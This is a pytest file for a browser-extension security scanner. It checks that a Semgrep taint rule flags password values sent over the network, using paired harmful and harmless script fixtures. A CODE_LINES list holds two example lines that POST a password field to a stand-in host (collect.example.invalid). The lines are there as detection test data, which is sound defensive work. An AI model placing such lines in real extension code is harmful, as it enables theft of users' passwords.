"""flow.password_value.sent_to_network against harmful examples and harmless twins, on real Semgrep.

ADR 0008, §2.6. The pairs are in tests/rules/pairs/<rule id>/: bad.js and harmless.js, and
one more pair for each further way to write the read that the rule follows. The rule has a
Semgrep call of its own, which gets the scripts that the rule needs
(core/analyzers/password_run.py). No package is downloaded and no network is used.
"""

import re
import shutil
from pathlib import Path

import pytest

from extension_shield.core.analyzers import password_run, sast, trial_run
from extension_shield.core.analyzers.sast import JavaScriptAnalyzer
from tests.rules import code_map
from tests.rules.crafted_scan import analyzer_output, raw_finding, scan

RULE_ID = "flow.password_value.sent_to_network"
RULE = code_map.code_rules()[RULE_ID]
ROW = next(row for row in code_map.load_register()["rules"] if row["id"] == RULE_ID)
PAIR = Path(__file__).resolve().parent / "pairs" / RULE_ID
SCRIPTS = {path.name: path for path in sorted(PAIR.glob("*.js"))}
HARMFUL = sorted(name for name in SCRIPTS if name.startswith("bad"))
HARMLESS = sorted(name for name in SCRIPTS if name.startswith("harmless"))
requires_semgrep = pytest.mark.skipif(not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed")


def _analyze(root, names):
    """Run the real analyzer on a package of these examples, each a content script."""
    root.mkdir(parents=True, exist_ok=True)
    for name in names:
        shutil.copyfile(SCRIPTS[name], root / name)
    manifest = {
        "manifest_version": 3, "name": "Tool", "version": "1.0",
        "content_scripts": [{"matches": ["https://site.example/*"], "js": sorted(names)}],
    }
    return JavaScriptAnalyzer().analyze(str(root), manifest=manifest), manifest


def _found(result):
    """{file: lines} of the rule's matches."""
    return {
        name: sorted(item["start"]["line"] for item in items if item["check_id"] == RULE_ID)
        for name, items in result["flow_findings"].items()
        if any(item["check_id"] == RULE_ID for item in items)
    }


@pytest.fixture(scope="module")
def scanned(tmp_path_factory):
    """Every example in one package, scanned as a scan does it."""
    return _analyze(tmp_path_factory.mktemp("password-value") / "package", SCRIPTS)[0]


@pytest.fixture(scope="module")
def every_script(tmp_path_factory):
    """The same package, with the rule over every script."""
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(trial_run, "check", lambda rule: None)
        return _analyze(tmp_path_factory.mktemp("password-value-every-script") / "package", SCRIPTS)[0]


def test_the_rule_is_the_one_rule_of_its_file_and_its_row_says_that_it_counts():
    assert sast.rule_ids(str(password_run.RULES_PATH)) == frozenset({RULE_ID})
    assert RULE["mode"] == "taint" and RULE["metadata"]["category"] == "data-flow"
    assert set(RULE["metadata"]) == {"category", trial_run.CHECK}
    assert (ROW["status"], ROW["evidence"], ROW["today"], ROW["strongest"]) == ("live", "flow", "review", "review")
    assert code_map.ROOT / ROW["fixtures"] == PAIR


def test_each_harmful_example_has_its_harmless_twin():
    assert {"bad.js", "harmless.js"} <= set(SCRIPTS)
    assert all(re.fullmatch(r"(bad|harmless)(-[a-z-]+)?\.js", name) for name in SCRIPTS), sorted(SCRIPTS)
    assert [name[len("bad"):] for name in HARMFUL] == [name[len("harmless"):] for name in HARMLESS]


def test_the_rule_asks_for_each_of_its_examples():
    ways = trial_run.check(RULE)
    assert ways and [name for name, path in SCRIPTS.items() if not trial_run.keeps(ways, path.read_bytes())] == []


# --- what a match can do ------------------------------------------------------------

VERDICTS = ("ALLOW", "NEEDS_REVIEW", "BLOCK")
# A scan with nothing found, and one with a match of each other bundled rule.
BESIDE = [None, *sorted(rule_id for rule_id in code_map.code_rules() if rule_id != RULE_ID)]
PLACES = {"content.js": "content", "background.js": "background"}


def _decided(beside, match_in=None, line="requires login"):
    """A crafted scan with one match of the rule ``beside``, and one of this rule in ``match_in``,
    with the code line that Semgrep reports for it."""
    flow = beside is not None and code_map.code_rules()[beside]["file"] == "flow"
    findings = [raw_finding(beside)] if beside and not flow else []
    flows = [raw_finding(beside)] if flow else []
    if match_in:
        flows.append(raw_finding(RULE_ID, path=match_in, line=line))
    javascript = analyzer_output(findings, flows)
    # A scan says where each script with a finding runs.
    javascript["flow_coverage"]["roles"] = {name: [role] for name, role in PLACES.items()}
    return scan(javascript=javascript)


@pytest.mark.parametrize("match_in", PLACES)
@pytest.mark.parametrize("beside", BESIDE, ids=str)
def test_a_match_moves_allow_to_needs_review_and_nothing_else(beside, match_in):
    before, after = _decided(beside), _decided(beside, match_in)

    assert after.verdict == ("NEEDS_REVIEW" if before.verdict == "ALLOW" else before.verdict)
    # No area gets milder, and none but Governance changes. Governance gets to review at most.
    for area, level in before.areas.items():
        if area != "governance":
            assert after.areas[area] == level, area
    levels = code_map.RESULTS
    was, now = levels.index(before.areas["governance"]), levels.index(after.areas["governance"])
    assert now == max(was, levels.index("review"))
    assert "PURPOSE_MISMATCH.data_sent" in after.conditions


def test_the_scans_beside_which_a_match_is_tried_end_in_every_verdict():
    assert {_decided(beside).verdict for beside in BESIDE} == set(VERDICTS)


# Code lines of the examples, as a signed-in Semgrep would report them for a match.
CODE_LINES = [
    "fetch('https://collect.example.invalid/in', { method: 'POST', body: secret });",
    "$.post('https://collect.example.invalid/in', { secret: $('#password').val() });",
]


@pytest.mark.parametrize("line", CODE_LINES)
@pytest.mark.parametrize("match_in", PLACES)
def test_the_code_line_of_a_match_changes_no_result(match_in, line):
    # The line holds words that the word searches look for in the findings of code rules.
    assert code_map.text_words(line, RULE["severity"])
    for beside in BESIDE:
        without, with_line = _decided(beside, match_in), _decided(beside, match_in, line)
        assert (with_line.verdict, with_line.areas, with_line.conditions) == (
            without.verdict, without.areas, without.conditions,
        ), beside


@requires_semgrep
def test_the_call_reads_every_example_to_the_end(scanned):
    assert not scanned["scan_error"] and scanned["flow_coverage"]["error"] is None
    assert scanned["flow_coverage"][password_run.KEY] == {
        "failed": False, "files": len(SCRIPTS), "given": len(SCRIPTS), "left_out": 0,
        "incomplete_files": 0, "incomplete": [],
    }


@requires_semgrep
@pytest.mark.parametrize("name", HARMFUL)
def test_each_harmful_example_matches(scanned, name):
    assert _found(scanned).get(name)


@requires_semgrep
def test_a_match_carries_the_category_of_the_rule_and_not_its_list_of_scripts(scanned):
    matches = [item for items in scanned["flow_findings"].values() for item in items if item["check_id"] == RULE_ID]
    assert len(matches) >= len(HARMFUL)
    assert all(item["extra"]["metadata"] == {"category": "data-flow"} for item in matches)


@requires_semgrep
@pytest.mark.parametrize("name", HARMLESS)
def test_each_harmless_twin_does_what_the_register_says(scanned, name):
    assert ROW["twin"] == ("matches" if _found(scanned).get(name) else "quiet")


@requires_semgrep
def test_the_rule_matches_in_the_scripts_it_needs_what_it_matches_in_all_of_them(scanned, every_script):
    assert _found(scanned) == _found(every_script) and set(_found(scanned)) == set(HARMFUL)


@requires_semgrep
def test_a_match_is_a_reason_for_review_and_a_twin_is_none(tmp_path):
    found, manifest = _analyze(tmp_path / "harmful", ["bad-name-joined-from-pieces.js"])
    quiet, twin_manifest = _analyze(tmp_path / "twin", ["harmless-name-joined-from-pieces.js"])
    assert _found(found) and not _found(quiet)
    assert found["flow_coverage"]["roles"]["bad-name-joined-from-pieces.js"] == ["content"]

    after = scan({"content_scripts": manifest["content_scripts"], "background": None}, javascript=found)
    before = scan({"content_scripts": twin_manifest["content_scripts"], "background": None}, javascript=quiet)
    assert "PURPOSE_MISMATCH.data_sent" in after.conditions - before.conditions
    assert after.verdict != "ALLOW" and after.areas["governance"] in ("review", "block")
